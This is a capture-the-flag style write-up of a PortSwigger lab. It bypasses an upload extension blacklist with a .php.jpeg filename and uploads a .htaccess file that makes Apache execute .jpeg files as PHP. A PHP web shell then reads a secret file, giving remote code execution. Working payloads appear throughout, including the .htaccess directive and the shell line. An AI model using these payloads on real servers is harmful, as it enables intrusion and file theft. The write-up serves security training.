## Lab

**PortSwigger Web Security Academy — File Upload**

**Lab:** Web shell upload via extension blacklist bypass

**Credentials:**

```text
Username: wiener
Password: peter
```

---

# 1. Objective

The application contains a vulnerable image upload function.

Certain file extensions are blacklisted, but the blacklist can be bypassed because of a flaw in the server configuration.

The goal is to:

1. Login as `wiener`.
    
2. Upload a PHP web shell.
    
3. Bypass the PHP extension blacklist.
    
4. Configure the upload directory to execute `.jpeg` files as PHP.
    
5. Execute the web shell.
    
6. Read:
    

```text
/home/carlos/secret
```

7. Submit the secret to solve the lab.
    

---

# 2. Initial Testing

After logging in:

```text
wiener:peter
```

I found an avatar upload functionality.

I first tried to upload:

```text
shell.PHP
```

The application rejected it:

```text
Sorry, php files are not allowed
```

This indicates that the application has a blacklist for PHP-related extensions.

---

# 3. Blacklist Bypass

I changed the filename to:

```text
shell.php.jpeg
```

The application accepted the file.

However, when requesting:

```http
GET /files/avatars/shell.php.jpeg HTTP/2
```

the server returned the PHP source code instead of executing it.

This is expected because the final extension is:

```text
.jpeg
```

Therefore, Apache does not normally treat the file as PHP.

---

# 4. Understanding the Problem

At this point there are two separate issues:

```text
Blacklist
   ↓
shell.php → blocked
shell.php.jpeg → accepted
```

But:

```text
shell.php.jpeg
   ↓
.jpeg
   ↓
Apache treats it as an image
   ↓
PHP is not executed
```

So bypassing the blacklist alone is not enough.

We need to make Apache interpret `.jpeg` files as PHP.

---

# 5. `.htaccess` Configuration

The upload directory is served by Apache.

Apache supports directory-specific configuration through:

```text
.htaccess
```

I created a file named exactly:

```text
.htaccess
```

with the following content:

```apache
AddType application/x-httpd-php .jpeg
```

This tells Apache to treat files ending in:

```text
.jpeg
```

as PHP files.

---

# 6. Uploading `.htaccess`

The important part of the multipart request was:

```http
Content-Disposition: form-data; name="avatar"; filename=".htaccess"
```

The file content was:

```apache
AddType application/x-httpd-php .jpeg
```

The `.htaccess` file was uploaded into the same directory as the avatar:

```text
/files/avatars/
```

This is important because `.htaccess` configuration applies to its directory and its subdirectories.

---

# 7. Creating the Web Shell

The PHP web shell contained:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

The shell was saved as:

```text
shell.php.jpeg
```

The `.jpeg` extension allowed it to bypass the blacklist.

---

# 8. Execution

After uploading `.htaccess`, I accessed:

```http
GET /files/avatars/shell.php.jpeg HTTP/2
```

Because of:

```apache
AddType application/x-httpd-php .jpeg
```

Apache treated the `.jpeg` file as PHP.

The PHP code executed:

```php
file_get_contents('/home/carlos/secret')
```

and returned Carlos's secret in the HTTP response.

I submitted the returned secret using the **Submit solution** button and successfully solved the lab.

---

# 9. Complete Attack Chain

```text
Avatar Upload
      ↓
PHP blacklist
      ↓
shell.php → Blocked
      ↓
shell.php.jpeg → Accepted
      ↓
But .jpeg is not executed
      ↓
Upload .htaccess
      ↓
AddType application/x-httpd-php .jpeg
      ↓
Apache treats .jpeg as PHP
      ↓
Access shell.php.jpeg
      ↓
PHP execution
      ↓
Read /home/carlos/secret
      ↓
Remote Code Execution
```

---

# 10. Why the Blacklist Failed

The application relies on a blacklist such as:

```text
.php
.php3
.php4
.php5
```

The problem is that a blacklist attempts to identify dangerous extensions rather than enforcing a strict allowlist.

By using:

```text
shell.php.jpeg
```

the filename does not end with:

```text
.php
```

so it passes the blacklist.

The real security issue becomes worse because Apache can be reconfigured through the uploaded `.htaccess` file.

---

# 11. Why `.htaccess` Is Important

The `.htaccess` file contains:

```apache
AddType application/x-httpd-php .jpeg
```

Conceptually:

```text
.jpeg
  ↓
Apache normally
  ↓
Image / static file

After .htaccess
  ↓
.jpeg
  ↓
PHP interpreter
```

Therefore:

```text
shell.php.jpeg
```

can become executable PHP.

---

# 12. Important Lesson

There are **two vulnerabilities/weaknesses working together**:

### 1. Extension Blacklist Bypass

```text
shell.php
     ↓
Blocked

shell.php.jpeg
     ↓
Accepted
```

### 2. Dangerous Apache Configuration

```text
.htaccess
     ↓
AddType application/x-httpd-php .jpeg
     ↓
.jpeg becomes executable
```

Combined:

```text
Blacklist Bypass
+
Server Configuration Abuse
=
RCE
```

---

# 13. What to Check in Real Bug Bounty Testing

When a target uses an extension blacklist, don't stop after trying:

```text
.php
```

Understand:

```text
How is the filename validated?
What extensions are blacklisted?
Is there an allowlist?
How is the final extension determined?
Where is the file stored?
What web server is being used?
Can uploaded configuration files affect the directory?
Are uploaded files executable?
```

---

# 14. Important Observation

The filename:

```text
shell.php.jpeg
```

was accepted, but initially returned PHP source code.

That behavior was useful evidence.

It showed:

```text
Upload successful
+
File accessible
+
PHP content preserved
-
PHP execution
```

Therefore the next hypothesis was:

> **Can the server configuration be changed so that `.jpeg` is interpreted as PHP?**

The `.htaccess` upload provided the missing step.

---

# 15. Burp Workflow

The practical workflow was:

```text
Browser
   ↓
Upload avatar
   ↓
Burp Proxy
   ↓
Capture multipart request
   ↓
Change filename
   ↓
Test shell.php.jpeg
   ↓
Observe source code
   ↓
Upload .htaccess
   ↓
Configure .jpeg as PHP
   ↓
Request shell.php.jpeg
   ↓
Observe execution
```

---

# 16. Key Takeaways

### Blacklist ≠ Secure File Upload

Blocking:

```text
.php
```

doesn't necessarily prevent executable files.

---

### Always investigate the storage environment

Knowing:

```text
Apache
```

is important because Apache may support directory-level configuration through `.htaccess`.

---

### Upload success isn't the end

The important questions are:

```text
Can I upload it?
        ↓
Where is it stored?
        ↓
Can I access it?
        ↓
How is it interpreted?
        ↓
Can it execute?
```

---

### Source code disclosure can be a useful clue

When:

```text
shell.php.jpeg
```

returned the PHP source instead of executing, that wasn't the final result.

It revealed that:

```text
The PHP payload reached the server intact,
but the current handler for .jpeg was not PHP.
```

That led to the `.htaccess` configuration attack.

---

# 17. Lab Classification

```text
Category:
File Upload

Primary Technique:
Extension Blacklist Bypass

Secondary Technique:
.htaccess Configuration Abuse

Impact:
Remote Code Execution

Web Server:
Apache

Execution Method:
Treat .jpeg as PHP
```

---

# 18. Related Files

This lab belongs primarily to:

```text
File-Upload-Validation-Bypass.md
```

It should also be reviewed alongside:

```text
File-Upload-File-Execution.md
File-Upload-Advanced-Techniques.md
```

because it combines:

```text
Validation Bypass
+
Server Configuration
+
File Execution
```

---

# 19. One-Line Summary

> **A weak extension blacklist allowed a PHP web shell to be uploaded with a `.php.jpeg` extension, while an uploaded `.htaccess` file configured Apache to execute `.jpeg` files as PHP, resulting in Remote Code Execution.**